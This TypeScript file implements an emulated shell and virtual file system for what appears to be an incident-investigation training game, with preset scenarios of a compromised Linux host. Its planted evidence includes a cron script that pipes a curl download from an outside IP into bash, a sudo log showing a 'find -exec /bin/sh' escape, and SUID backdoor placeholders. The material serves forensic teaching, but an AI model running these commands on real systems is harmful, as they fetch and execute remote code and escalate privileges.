import { tokenizeCommandLine } from './cliParser';

/**
 * Safely compiles regular expressions, preventing unhandled SyntaxErrors on invalid inputs (e.g. '[').
 */
export function createSafeRegExp(
  pattern: string,
  flags = '',
  cmd = 'grep'
): { regex: RegExp; error?: never } | { regex?: never; error: string } {
  try {
    return { regex: new RegExp(pattern, flags) };
  } catch {
    if (pattern.includes('[') && !pattern.includes(']')) {
      return { error: `${cmd}: Unmatched [` };
    }
    if (pattern.includes('(') && !pattern.includes(')')) {
      return { error: `${cmd}: Unmatched (` };
    }
    if (pattern.includes('{') && !pattern.includes('}')) {
      return { error: `${cmd}: Unmatched {` };
    }
    if (pattern.endsWith('\\') && !pattern.endsWith('\\\\')) {
      return { error: `${cmd}: Trailing backslash` };
    }
    return { error: `${cmd}: Unmatched ${pattern}` };
  }
}

/**
 * Escapes regex special characters except wildcard '*' for glob matching.
 */
export function escapeRegexExceptWildcard(pattern: string): string {
  return pattern.replace(/[.+?^${}()|[\]\\]/g, '\\$&');
}

export interface VfsNode {
  type: 'file' | 'dir';
  name: string;
  permissions: string; // e.g. "rwxr-xr-x", "rwsr-xr-x"
  owner: string; // e.g. "root:root", "developer:developer"
  size: number;
  mtime: string;
  content?: string;
  children?: Record<string, VfsNode>;
}

export type VfsPresetId = 'boss_sector_0' | 'case_linux_suid_cron' | 'default';

export class VfsSession {
  public root: VfsNode;
  public cwd: string = '/home/operator';
  public user: string = 'operator';
  public hostname: string = 'cyberzero-host';
  public presetId: VfsPresetId;
  public history: string[] = [];

  constructor(presetId: VfsPresetId = 'default') {
    this.presetId = presetId;
    this.root = createVfsPresetTree(presetId);
  }

  /**
   * Resolves absolute or relative path against current working directory.
   */
  public resolvePath(pathInput: string): string {
    const trimmed = pathInput.trim();
    if (!trimmed || trimmed === '.') return this.cwd;
    if (trimmed === '~') return `/home/${this.user}`;
    if (trimmed.startsWith('~/')) return `/home/${this.user}/${trimmed.slice(2)}`;

    let parts: string[];
    if (trimmed.startsWith('/')) {
      parts = trimmed.split('/').filter(Boolean);
    } else {
      parts = (this.cwd + '/' + trimmed).split('/').filter(Boolean);
    }

    const resolved: string[] = [];
    for (const part of parts) {
      if (part === '.') continue;
      if (part === '..') {
        if (resolved.length > 0) resolved.pop();
      } else {
        resolved.push(part);
      }
    }

    return '/' + resolved.join('/');
  }

  /**
   * Traverses to node by path.
   */
  public getNode(pathInput: string): VfsNode | null {
    const absPath = this.resolvePath(pathInput);
    if (absPath === '/') return this.root;

    const parts = absPath.split('/').filter(Boolean);
    let current: VfsNode = this.root;

    for (const part of parts) {
      if (current.type !== 'dir' || !current.children || !current.children[part]) {
        return null;
      }
      current = current.children[part];
    }

    return current;
  }

  /**
   * Executes a command string, supporting single commands and pipes '|'.
   */
  public execute(cmdLine: string): { output: string; exitCode: number } {
    try {
      const trimmed = cmdLine.trim();
      if (!trimmed) return { output: '', exitCode: 0 };
      this.history.push(trimmed);

      // Support pipes
      const pipeSegments = splitByPipe(trimmed);
      if (pipeSegments.length > 1) {
        let pipeInput = '';
        let exitCode = 0;

        for (let i = 0; i < pipeSegments.length; i++) {
          const seg = pipeSegments[i].trim();
          const res = this.executeSingle(seg, pipeInput);
          pipeInput = res.output;
          exitCode = res.exitCode;
          const isGrepNoMatch = seg.toLowerCase().startsWith('grep') && exitCode === 1;
          if (exitCode !== 0 && !isGrepNoMatch) {
            return { output: res.output, exitCode };
          }
        }
        return { output: pipeInput, exitCode };
      }

      return this.executeSingle(trimmed);
    } catch (err) {
      const msg = err instanceof Error ? err.message : String(err);
      return { output: `bash: internal error: ${msg}`, exitCode: 1 };
    }
  }

  private executeSingle(cmdSegment: string, pipedStdin?: string): { output: string; exitCode: number } {
    // Strip redirection for emulation
    const cleanCmd = cmdSegment
      .replace(/\s*(?:2>|1>|>|&>)\s*\/dev\/null/g, '')
      .replace(/\s*2>&1/g, '')
      .trim();
    const rawTokens = tokenizeCommandLine(cleanCmd);
    const tokens = rawTokens.filter(
      (t) => t !== '2>/dev/null' && t !== '2>&1' && t !== '>/dev/null' && t !== '&>/dev/null'
    );
    if (tokens.length === 0) return { output: '', exitCode: 0 };

    const cmd = tokens[0].toLowerCase();
    const args = tokens.slice(1);

    switch (cmd) {
      case 'pwd':
        return { output: this.cwd, exitCode: 0 };

      case 'whoami':
        return { output: this.user, exitCode: 0 };

      case 'id':
        return {
          output: `uid=1000(${this.user}) gid=1000(${this.user}) groups=1000(${this.user}),27(sudo)`,
          exitCode: 0
        };

      case 'cd': {
        const target = args[0] || '~';
        const abs = this.resolvePath(target);
        const node = this.getNode(abs);
        if (!node) {
          return { output: `bash: cd: ${target}: No such file or directory`, exitCode: 1 };
        }
        if (node.type !== 'dir') {
          return { output: `bash: cd: ${target}: Not a directory`, exitCode: 1 };
        }
        this.cwd = abs;
        return { output: '', exitCode: 0 };
      }

      case 'ls': {
        const flags = args.filter((a) => a.startsWith('-'));
        const paths = args.filter((a) => !a.startsWith('-'));
        const showAll = flags.some((f) => f.includes('a'));
        const showLong = flags.some((f) => f.includes('l'));

        const targetPath = paths[0] || '.';
        const node = this.getNode(targetPath);
        if (!node) {
          return { output: `ls: cannot access '${targetPath}': No such file or directory`, exitCode: 2 };
        }

        if (node.type === 'file') {
          return {
            output: showLong
              ? `${node.permissions} 1 ${node.owner} ${node.size} ${node.mtime} ${node.name}`
              : node.name,
            exitCode: 0
          };
        }

        const entries = Object.values(node.children || {});
        const filtered = showAll ? entries : entries.filter((e) => !e.name.startsWith('.'));

        if (showLong) {
          const lines = filtered.map(
            (e) => `${e.permissions} 1 ${e.owner} ${e.size} ${e.mtime} ${e.name}`
          );
          return { output: `total ${filtered.length * 4}\n` + lines.join('\n'), exitCode: 0 };
        }

        return { output: filtered.map((e) => e.name).join('  '), exitCode: 0 };
      }

      case 'cat': {
        if (pipedStdin && args.length === 0) {
          return { output: pipedStdin, exitCode: 0 };
        }
        if (args.length === 0) {
          return { output: 'cat: missing file operand', exitCode: 1 };
        }
        const outputs: string[] = [];
        for (const filePath of args) {
          const node = this.getNode(filePath);
          if (!node) {
            return { output: `cat: ${filePath}: No such file or directory`, exitCode: 1 };
          }
          if (node.type === 'dir') {
            return { output: `cat: ${filePath}: Is a directory`, exitCode: 1 };
          }
          outputs.push(node.content || '');
        }
        return { output: outputs.join('\n'), exitCode: 0 };
      }

      case 'head': {
        const text = pipedStdin ?? (args[0] ? this.getNode(args[0])?.content : '');
        if (text === undefined) {
          return { output: `head: cannot open '${args[0]}': No such file or directory`, exitCode: 1 };
        }
        const lines = text.split('\n').slice(0, 10);
        return { output: lines.join('\n'), exitCode: 0 };
      }

      case 'tail': {
        const text = pipedStdin ?? (args[0] ? this.getNode(args[0])?.content : '');
        if (text === undefined) {
          return { output: `tail: cannot open '${args[0]}': No such file or directory`, exitCode: 1 };
        }
        const allLines = text.split('\n');
        const lines = allLines.slice(Math.max(0, allLines.length - 10));
        return { output: lines.join('\n'), exitCode: 0 };
      }

      case 'grep': {
        let pattern: string | null = null;
        let fileArg: string | undefined = undefined;
        let ignoreCase = false;
        let invertMatch = false;
        let showLineNumbers = false;
        let countOnly = false;

        for (let i = 0; i < args.length; i++) {
          const a = args[i];
          if (a === '-e' && i + 1 < args.length) {
            pattern = args[++i].replace(/^["']|["']$/g, '');
          } else if (a.startsWith('-')) {
            if (a.includes('i')) ignoreCase = true;
            if (a.includes('v')) invertMatch = true;
            if (a.includes('n')) showLineNumbers = true;
            if (a.includes('c')) countOnly = true;
          } else if (pattern === null) {
            pattern = a.replace(/^["']|["']$/g, '');
          } else if (!fileArg) {
            fileArg = a.replace(/^["']|["']$/g, '');
          }
        }

        if (pattern === null) {
          return { output: 'Usage: grep [OPTION]... PATTERNS [FILE]...', exitCode: 2 };
        }

        let sourceText = pipedStdin || '';
        if (fileArg) {
          const node = this.getNode(fileArg);
          if (!node) {
            return { output: `grep: ${fileArg}: No such file or directory`, exitCode: 2 };
          }
          if (node.type === 'dir') {
            return { output: `grep: ${fileArg}: Is a directory`, exitCode: 2 };
          }
          sourceText = node.content || '';
        }

        const safeResult = createSafeRegExp(pattern, ignoreCase ? 'i' : '', 'grep');
        if (safeResult.error) {
          return { output: safeResult.error, exitCode: 2 };
        }
        const regex = safeResult.regex!;

        const lines = sourceText ? sourceText.split('\n') : [];
        const matched: string[] = [];
        lines.forEach((line, idx) => {
          const matches = invertMatch ? !regex.test(line) : regex.test(line);
          if (matches) {
            matched.push(showLineNumbers ? `${idx + 1}:${line}` : line);
          }
        });

        if (countOnly) {
          return { output: String(matched.length), exitCode: matched.length > 0 ? 0 : 1 };
        }

        return { output: matched.join('\n'), exitCode: matched.length > 0 ? 0 : 1 };
      }

      case 'find': {
        const valueIndices = new Set<number>();
        for (let i = 0; i < args.length; i++) {
          if (
            args[i] === '-name' ||
            args[i] === '-iname' ||
            args[i] === '-perm' ||
            args[i] === '-type' ||
            args[i] === '-user' ||
            args[i] === '-group' ||
            args[i] === '-size' ||
            args[i] === '-maxdepth'
          ) {
            if (i + 1 < args.length) {
              valueIndices.add(i + 1);
            }
          }
        }

        const pathArg = args.find((a, idx) => !a.startsWith('-') && !valueIndices.has(idx));
        const rootPath = pathArg || '.';
        const permIdx = args.findIndex((a) => a === '-perm');
        if (permIdx !== -1 && permIdx + 1 >= args.length) {
          return { output: "find: missing argument to '-perm'", exitCode: 1 };
        }
        const permFilter = permIdx !== -1 ? args[permIdx + 1] : null;

        const nameIdx = args.findIndex((a) => a === '-name' || a === '-iname');
        if (nameIdx !== -1 && nameIdx + 1 >= args.length) {
          return { output: `find: missing argument to '${args[nameIdx]}'`, exitCode: 1 };
        }
        const isCaseInsensitive = nameIdx !== -1 && args[nameIdx] === '-iname';
        const nameFilter = nameIdx !== -1 ? args[nameIdx + 1].replace(/^["']|["']$/g, '') : null;

        const typeIdx = args.findIndex((a) => a === '-type');
        if (typeIdx !== -1 && typeIdx + 1 >= args.length) {
          return { output: "find: missing argument to '-type'", exitCode: 1 };
        }
        const typeFilter = typeIdx !== -1 ? args[typeIdx + 1] : null;

        const results: string[] = [];
        const startNode = this.getNode(rootPath);
        const absStart = this.resolvePath(rootPath);

        if (!startNode) {
          return { output: `find: '${rootPath}': No such file or directory`, exitCode: 1 };
        }

        let nameRegex: RegExp | null = null;
        if (nameFilter !== null) {
          const escaped = escapeRegexExceptWildcard(nameFilter);
          const safe = createSafeRegExp(
            '^' + escaped.replace(/\*/g, '.*') + '$',
            isCaseInsensitive ? 'i' : '',
            'find'
          );
          if (safe.error) {
            return { output: safe.error, exitCode: 2 };
          }
          nameRegex = safe.regex!;
        }

        const walk = (curr: VfsNode, currPath: string) => {
          let matches = true;

          if (permFilter) {
            // SUID search matching 4000, -4000, /4000, -u=s
            const isSuidSearch = permFilter === '-4000' || permFilter === '/4000' || permFilter === '-u=s' || permFilter === '4000';
            if (isSuidSearch) {
              const hasSuid = curr.permissions.includes('s');
              if (!hasSuid) matches = false;
            }
          }

          if (typeFilter) {
            if (typeFilter === 'f' && curr.type !== 'file') matches = false;
            if (typeFilter === 'd' && curr.type !== 'dir') matches = false;
          }

          if (nameFilter !== null && nameRegex) {
            if (!nameRegex.test(curr.name)) matches = false;
          }

          if (matches && curr !== startNode) {
            results.push(currPath);
          }

          if (curr.type === 'dir' && curr.children) {
            for (const childName of Object.keys(curr.children)) {
              const child = curr.children[childName];
              const childPath = currPath === '/' ? `/${childName}` : `${currPath}/${childName}`;
              walk(child, childPath);
            }
          }
        };

        walk(startNode, absStart);
        return { output: results.join('\n'), exitCode: 0 };
      }

      case 'ps': {
        if (this.presetId === 'boss_sector_0') {
          return {
            output: `USER       PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root         1  0.0  0.1 168444 11204 ?        Ss   00:00   0:01 /sbin/init
root      1420  0.0  0.2  72300  8400 ?        Ss   03:41   0:00 sshd: developer [priv]
developer 1422  0.0  0.1  14200  4100 pts/0    Ss   03:41   0:00 -bash
root      2104  0.0  0.0   9800  2100 ?        S    03:43   0:00 /usr/sbin/cron -f
operator  2510  0.0  0.0  14100  3800 pts/1    R+   04:12   0:00 ps ${args.join(' ')}`,
            exitCode: 0
          };
        } else {
          return {
            output: `USER       PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root         1  0.0  0.1 168444 11204 ?        Ss   00:00   0:01 /sbin/init
root       602  0.0  0.1  15800  8120 ?        Ss   00:00   0:00 /usr/sbin/cron -f
root      4401  0.0  0.2  72300  8200 ?        Ss   01:12   0:00 sshd: backup_svc [priv]
root      4510  0.0  0.0  14100  3200 ?        S    01:14   0:00 su root
operator  5012  0.0  0.0  14200  4100 pts/0    R+   02:15   0:00 ps ${args.join(' ')}`,
            exitCode: 0
          };
        }
      }

      case 'crontab': {
        if (args.includes('-l')) {
          if (this.presetId === 'case_linux_suid_cron') {
            return {
              output: `# Crontab for system-wide tasks
SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin
*/10 * * * * root /tmp/.hidden_daemon/syncer.sh > /dev/null 2>&1`,
              exitCode: 0
            };
          }
          return { output: 'no crontab for ' + this.user, exitCode: 1 };
        }
        return { output: 'crontab: usage error: file name must be specified for replace', exitCode: 1 };
      }

      case 'stat': {
        const target = args[0];
        if (!target) return { output: 'stat: missing operand', exitCode: 1 };
        const node = this.getNode(target);
        if (!node) return { output: `stat: cannot stat '${target}': No such file or directory`, exitCode: 1 };
        return {
          output: `  File: ${node.name}
  Size: ${node.size}  Blocks: 8  IO Block: 4096  ${node.type === 'dir' ? 'directory' : 'regular file'}
Access: (${node.permissions})  Uid: (${node.owner.split(':')[0]})   Gid: (${node.owner.split(':')[1]})
Modify: ${node.mtime}`,
          exitCode: 0
        };
      }

      case 'echo': {
        let echoArgs = args;
        let interpretEscapes = false;
        while (echoArgs.length > 0 && echoArgs[0].startsWith('-') && echoArgs[0].length > 1) {
          const flag = echoArgs[0];
          if (/^-[en]+$/.test(flag)) {
            if (flag.includes('e')) interpretEscapes = true;
            echoArgs = echoArgs.slice(1);
          } else {
            break;
          }
        }
        let text = echoArgs.join(' ');
        if (interpretEscapes) {
          text = text
            .replace(/\\n/g, '\n')
            .replace(/\\t/g, '\t')
            .replace(/\\r/g, '\r')
            .replace(/\\\\/g, '\\');
        }
        return { output: text, exitCode: 0 };
      }

      case 'wc': {
        let countLines = false;
        let countWords = false;
        let countChars = false;
        const fileArgs: string[] = [];

        for (const a of args) {
          if (a.startsWith('-')) {
            if (a.includes('l')) countLines = true;
            if (a.includes('w')) countWords = true;
            if (a.includes('c') || a.includes('m')) countChars = true;
          } else {
            fileArgs.push(a);
          }
        }

        const defaultAll = !countLines && !countWords && !countChars;
        if (defaultAll) {
          countLines = true;
          countWords = true;
          countChars = true;
        }

        const countText = (str: string) => {
          let lines = 0;
          if (str.length > 0) {
            const trimmedTrailing = str.endsWith('\n') ? str.slice(0, -1) : str;
            lines = trimmedTrailing.length > 0 ? trimmedTrailing.split('\n').length : 1;
          }
          const words = str.trim() ? str.trim().split(/\s+/).length : 0;
          const chars = str.length;
          return { lines, words, chars };
        };

        const formatCounts = (c: { lines: number; words: number; chars: number }, label?: string) => {
          const parts: string[] = [];
          if (countLines) parts.push(String(c.lines));
          if (countWords) parts.push(String(c.words));
          if (countChars) parts.push(String(c.chars));
          if (label) parts.push(label);
          return parts.join(' ');
        };

        if (fileArgs.length === 0) {
          const input = pipedStdin ?? '';
          const counts = countText(input);
          return { output: formatCounts(counts), exitCode: 0 };
        }

        const linesOutput: string[] = [];
        let totalLines = 0;
        let totalWords = 0;
        let totalChars = 0;

        for (const filePath of fileArgs) {
          const node = this.getNode(filePath);
          if (!node) {
            return { output: `wc: ${filePath}: No such file or directory`, exitCode: 1 };
          }
          if (node.type === 'dir') {
            return { output: `wc: ${filePath}: Is a directory`, exitCode: 1 };
          }
          const content = node.content || '';
          const counts = countText(content);
          totalLines += counts.lines;
          totalWords += counts.words;
          totalChars += counts.chars;
          linesOutput.push(formatCounts(counts, filePath));
        }

        if (fileArgs.length > 1) {
          linesOutput.push(
            formatCounts({ lines: totalLines, words: totalWords, chars: totalChars }, 'total')
          );
        }

        return { output: linesOutput.join('\n'), exitCode: 0 };
      }

      case 'clear':
        return { output: '\x1b[2J\x1b[H', exitCode: 0 };

      case 'help':
        return {
          output: `CYBER//ZERO Virtual Terminal Engine
Supported commands: pwd, whoami, id, cd, ls, cat, head, tail, grep, find, ps, crontab, stat, echo, wc, clear, help.
Pipes (|) and standard arguments are fully supported.`,
          exitCode: 0
        };

      default:
        return { output: `bash: ${cmd}: command not found`, exitCode: 127 };
    }
  }
}

function splitByPipe(input: string): string[] {
  const parts: string[] = [];
  let current = '';
  let inQuote = false;
  let quoteChar = '';

  for (let i = 0; i < input.length; i++) {
    const ch = input[i];
    if ((ch === '"' || ch === "'") && (i === 0 || input[i - 1] !== '\\')) {
      if (!inQuote) {
        inQuote = true;
        quoteChar = ch;
      } else if (quoteChar === ch) {
        inQuote = false;
      }
    }
    if (ch === '|' && !inQuote) {
      parts.push(current);
      current = '';
      continue;
    }
    current += ch;
  }
  if (current) parts.push(current);
  return parts;
}

/**
 * Creates isolated file tree snapshots for presets.
 */
function createVfsPresetTree(presetId: VfsPresetId): VfsNode {
  const root: VfsNode = {
    type: 'dir',
    name: '',
    permissions: 'rwxr-xr-x',
    owner: 'root:root',
    size: 4096,
    mtime: '2026-10-28 01:00:00',
    children: {
      bin: {
        type: 'dir',
        name: 'bin',
        permissions: 'rwxr-xr-x',
        owner: 'root:root',
        size: 4096,
        mtime: '2026-10-28 01:00:00',
        children: {
          bash: { type: 'file', name: 'bash', permissions: 'rwxr-xr-x', owner: 'root:root', size: 1183448, mtime: '2026-10-28 01:00:00' },
          sh: { type: 'file', name: 'sh', permissions: 'rwxr-xr-x', owner: 'root:root', size: 125000, mtime: '2026-10-28 01:00:00' },
          ps: { type: 'file', name: 'ps', permissions: 'rwxr-xr-x', owner: 'root:root', size: 142000, mtime: '2026-10-28 01:00:00' },
          ls: { type: 'file', name: 'ls', permissions: 'rwxr-xr-x', owner: 'root:root', size: 140000, mtime: '2026-10-28 01:00:00' },
          cat: { type: 'file', name: 'cat', permissions: 'rwxr-xr-x', owner: 'root:root', size: 45000, mtime: '2026-10-28 01:00:00' },
          echo: { type: 'file', name: 'echo', permissions: 'rwxr-xr-x', owner: 'root:root', size: 35000, mtime: '2026-10-28 01:00:00' }
        }
      },
      usr: {
        type: 'dir',
        name: 'usr',
        permissions: 'rwxr-xr-x',
        owner: 'root:root',
        size: 4096,
        mtime: '2026-10-28 01:00:00',
        children: {
          bin: {
            type: 'dir',
            name: 'bin',
            permissions: 'rwxr-xr-x',
            owner: 'root:root',
            size: 4096,
            mtime: '2026-10-28 01:00:00',
            children: {
              find: { type: 'file', name: 'find', permissions: 'rwxr-xr-x', owner: 'root:root', size: 320000, mtime: '2026-10-28 01:00:00' },
              passwd: { type: 'file', name: 'passwd', permissions: 'rwsr-xr-x', owner: 'root:root', size: 68208, mtime: '2026-10-28 01:00:00' },
              sudo: { type: 'file', name: 'sudo', permissions: 'rwsr-xr-x', owner: 'root:root', size: 182400, mtime: '2026-10-28 01:00:00' },
              grep: { type: 'file', name: 'grep', permissions: 'rwxr-xr-x', owner: 'root:root', size: 215000, mtime: '2026-10-28 01:00:00' },
              wc: { type: 'file', name: 'wc', permissions: 'rwxr-xr-x', owner: 'root:root', size: 42000, mtime: '2026-10-28 01:00:00' }
            }
          },
          local: {
            type: 'dir',
            name: 'local',
            permissions: 'rwxr-xr-x',
            owner: 'root:root',
            size: 4096,
            mtime: '2026-10-28 01:00:00',
            children: {
              bin: {
                type: 'dir',
                name: 'bin',
                permissions: 'rwxr-xr-x',
                owner: 'root:root',
                size: 4096,
                mtime: '2026-10-28 01:00:00',
                children: {}
              }
            }
          }
        }
      },
      etc: {
        type: 'dir',
        name: 'etc',
        permissions: 'rwxr-xr-x',
        owner: 'root:root',
        size: 4096,
        mtime: '2026-10-28 01:00:00',
        children: {
          passwd: {
            type: 'file',
            name: 'passwd',
            permissions: 'rw-r--r--',
            owner: 'root:root',
            size: 1420,
            mtime: '2026-10-28 01:00:00',
            content: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
operator:x:1000:1000:CyberZero Operator,,,:/home/operator:/bin/bash`
          },
          shadow: {
            type: 'file',
            name: 'shadow',
            permissions: 'r--------',
            owner: 'root:shadow',
            size: 920,
            mtime: '2026-10-28 01:00:00',
            content: 'root:$6$v1k8a...:19240:0:99999:7:::'
          },
          crontab: {
            type: 'file',
            name: 'crontab',
            permissions: 'rw-r--r--',
            owner: 'root:root',
            size: 722,
            mtime: '2026-10-28 01:00:00',
            content: `# /etc/crontab: system-wide crontab
SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin
17 * * * * root cd / && run-parts --report /etc/cron.hourly`
          }
        }
      },
      var: {
        type: 'dir',
        name: 'var',
        permissions: 'rwxr-xr-x',
        owner: 'root:root',
        size: 4096,
        mtime: '2026-10-28 01:00:00',
        children: {
          log: {
            type: 'dir',
            name: 'log',
            permissions: 'rwxr-xr-x',
            owner: 'root:root',
            size: 4096,
            mtime: '2026-10-28 01:00:00',
            children: {
              'auth.log': {
                type: 'file',
                name: 'auth.log',
                permissions: 'rw-r-----',
                owner: 'root:adm',
                size: 260,
                mtime: '2026-10-28 01:00:00',
                content: `Oct 28 00:01:15 cyberzero sshd[1020]: Failed password for invalid user admin from 192.168.1.100 port 44100 ssh2
Oct 28 00:01:20 cyberzero sshd[1021]: Failed password for root from 192.168.1.100 port 44102 ssh2
Oct 28 00:02:00 cyberzero sshd[1025]: Accepted publickey for operator from 192.168.1.50 port 51200 ssh2`
              }
            }
          }
        }
      },
      home: {
        type: 'dir',
        name: 'home',
        permissions: 'rwxr-xr-x',
        owner: 'root:root',
        size: 4096,
        mtime: '2026-10-28 01:00:00',
        children: {
          operator: {
            type: 'dir',
            name: 'operator',
            permissions: 'rwxr-xr-x',
            owner: 'operator:operator',
            size: 4096,
            mtime: '2026-10-28 01:00:00',
            children: {
              'notes.txt': {
                type: 'file',
                name: 'notes.txt',
                permissions: 'rw-r--r--',
                owner: 'operator:operator',
                size: 240,
                mtime: '2026-10-28 01:00:00',
                content: '[OPERATOR LOG]: Incident investigation active. Check /var/log/auth.log and SUID binaries in /usr/local/bin.'
              }
            }
          }
        }
      },
      tmp: {
        type: 'dir',
        name: 'tmp',
        permissions: 'rwxrwxrwt',
        owner: 'root:root',
        size: 4096,
        mtime: '2026-10-28 01:00:00',
        children: {}
      }
    }
  };

  // Inject scenario-specific nodes
  if (presetId === 'boss_sector_0') {
    // 1. Logs
    root.children!.var.children!.log.children!['auth.log'] = {
      type: 'file',
      name: 'auth.log',
      permissions: 'rw-r-----',
      owner: 'root:adm',
      size: 480,
      mtime: '2026-10-28 03:43:10',
      content: `[03:40:15] sshd[1410]: Failed password for invalid user admin from 198.51.100.23 port 44200 ssh2
[03:40:40] sshd[1415]: Failed password for root from 198.51.100.23 port 44205 ssh2
[03:41:12] sshd[1420]: Accepted publickey for developer from 198.51.100.23 port 44211 ssh2
[03:42:05] sudo: developer : TTY=pts/0 ; PWD=/home/developer ; USER=root ; COMMAND=/usr/bin/find . -exec /bin/sh \\;
[03:42:40] systemd[1]: Created slice User Slice of UID 0.
[03:43:01] crontab[2104]: (root) REPLACE (root)
[03:43:10] chmod: changing permissions of '/usr/local/bin/backup_agent' to 4755 (SUID root)`
    };

    // 2. SUID Backdoor binary
    const localBin = root.children!.usr.children!.local.children!.bin;
    localBin.children!['backup_agent'] = {
      type: 'file',
      name: 'backup_agent',
      permissions: 'rwsr-xr-x', // SUID root
      owner: 'root:root',
      size: 94820,
      mtime: '2026-10-28 03:43:10',
      content: '# ELF 64-bit LSB executable, x86-64, dynamically linked (Backdoor SUID Agent)'
    };

    // 3. Sudoers
    root.children!.etc.children!['sudoers'] = {
      type: 'file',
      name: 'sudoers',
      permissions: 'r--r-----',
      owner: 'root:root',
      size: 420,
      mtime: '2026-10-28 01:00:00',
      content: `root ALL=(ALL:ALL) ALL
%sudo ALL=(ALL:ALL) ALL
developer ALL=(ALL) NOPASSWD: /usr/bin/find`
    };
  } else if (presetId === 'case_linux_suid_cron') {
    // 1. Auth log
    root.children!.var.children!.log.children!['auth.log'] = {
      type: 'file',
      name: 'auth.log',
      permissions: 'rw-r-----',
      owner: 'root:adm',
      size: 512,
      mtime: '2026-10-28 01:14:40',
      content: `Oct 28 01:11:45 prod-db sshd[4398]: Failed password for root from 185.220.101.5 port 55100 ssh2
Oct 28 01:12:04 prod-db sshd[4401]: Accepted password for backup_svc from 185.220.101.5 port 55102 ssh2
Oct 28 01:12:15 prod-db sudo: pam_unix(sudo:auth): authentication failure; logname=backup_svc uid=1002 euid=0 tty=/dev/pts/0
Oct 28 01:14:22 prod-db su[4510]: Successful su for root by backup_svc
Oct 28 01:14:40 prod-db useradd[4555]: new user: name=dark_admin, UID=0, GID=0, home=/root, shell=/bin/bash`
    };

    // 2. Crontab with malicious task
    root.children!.etc.children!['crontab'].content = `# /etc/crontab: system-wide crontab
SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin
17 * * * * root cd / && run-parts --report /etc/cron.hourly
25 6 * * * root test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
*/10 * * * * root /tmp/.hidden_daemon/syncer.sh > /dev/null 2>&1`;

    // 3. Malicious cron script
    root.children!.tmp.children!['.hidden_daemon'] = {
      type: 'dir',
      name: '.hidden_daemon',
      permissions: 'rwxr-xr-x',
      owner: 'root:root',
      size: 4096,
      mtime: '2026-10-28 01:13:00',
      children: {
        'syncer.sh': {
          type: 'file',
          name: 'syncer.sh',
          permissions: 'rwxr-xr-x',
          owner: 'root:root',
          size: 154,
          mtime: '2026-10-28 01:13:00',
          content: `#!/bin/bash
# Network sync agent
chmod 4755 /usr/local/bin/net_diagnostic
curl -s http://185.220.101.5:8080/beacon?host=$(hostname) | bash`
        }
      }
    };

    // 4. SUID binary in /usr/local/bin
    const localBin = root.children!.usr.children!.local.children!.bin;
    localBin.children!['net_diagnostic'] = {
      type: 'file',
      name: 'net_diagnostic',
      permissions: 'rwsr-xr-x', // SUID root
      owner: 'root:root',
      size: 88120,
      mtime: '2026-10-28 01:13:00',
      content: '# ELF 64-bit LSB executable (Privilege Escalation Artifact)'
    };
  }

  return root;
}

/**
 * Factory helper for creating VFS sessions.
 */
export function createVfsSession(presetId: VfsPresetId = 'default'): VfsSession {
  return new VfsSession(presetId);
}
